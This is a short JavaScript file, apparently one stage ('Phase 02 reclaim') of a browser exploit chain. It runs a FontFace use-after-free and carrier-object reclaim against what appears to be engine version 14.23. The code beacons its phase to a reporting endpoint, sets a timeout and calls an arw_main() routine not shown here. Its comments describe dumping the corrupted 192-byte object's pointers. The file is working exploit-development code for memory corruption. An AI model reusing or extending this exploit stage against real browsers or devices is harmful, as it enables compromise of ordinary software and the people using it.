/*
 * Phase 02 — trigger + winner dump, no add().
 *
 * Runs the upstream FontFace UAF/carrier chain and stops as soon as a carrier
 * matches the winner predicate. Every non-zero carrier is dumped, so the
 * report contains the full 192-byte object (head, pointers, tail) exactly as
 * the engine left it. No table is forged and no FontFaceSet::add() is called.
 *
 * If this page kills the guide, the trigger itself is unstable on 14.23 and
 * the crash point is still visible in the last beacon.
 */
(function () {
  'use strict';
  window.recon_beacon(
    '/beacon/PHASE_START',
    'phase=02_reclaim|stopAt=winner|carriers=' + window.RC.carrierCount + '|pairs=' + window.RC.pairCount + '|freeMode=' + window.RC.freeMode,
  );
  setTimeout(function () {
    window.settle('RECON_PHASE_TIMEOUT|02_reclaim', false);
  }, 180000);
  arw_main();
})();
